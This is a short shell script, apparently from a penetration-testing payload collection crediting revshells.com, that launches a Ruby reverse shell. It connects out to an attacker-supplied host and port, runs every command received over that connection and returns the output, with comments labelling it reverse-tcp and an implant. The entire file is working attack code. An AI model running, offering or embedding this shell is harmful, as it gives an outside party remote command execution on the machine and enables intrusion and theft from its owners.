#!/bin/sh
# @file ruby-popen.sh
# @brief Ruby reads lines from the connection, runs each one on a pipe and sends back what it printed.
# @author Santiago Caicedo
#
# source: revshells.com, Ruby no sh
# mode: reverse-tcp
# needs: ruby
# expect: none
# gap: implant

exec ruby -rsocket -e 'c=TCPSocket.new(ARGV[0],ARGV[1].to_i);while(cmd=c.gets);break if cmd.strip=="exit";IO.popen(cmd,"r"){|io|c.print io.read}end' "$1" "$2"
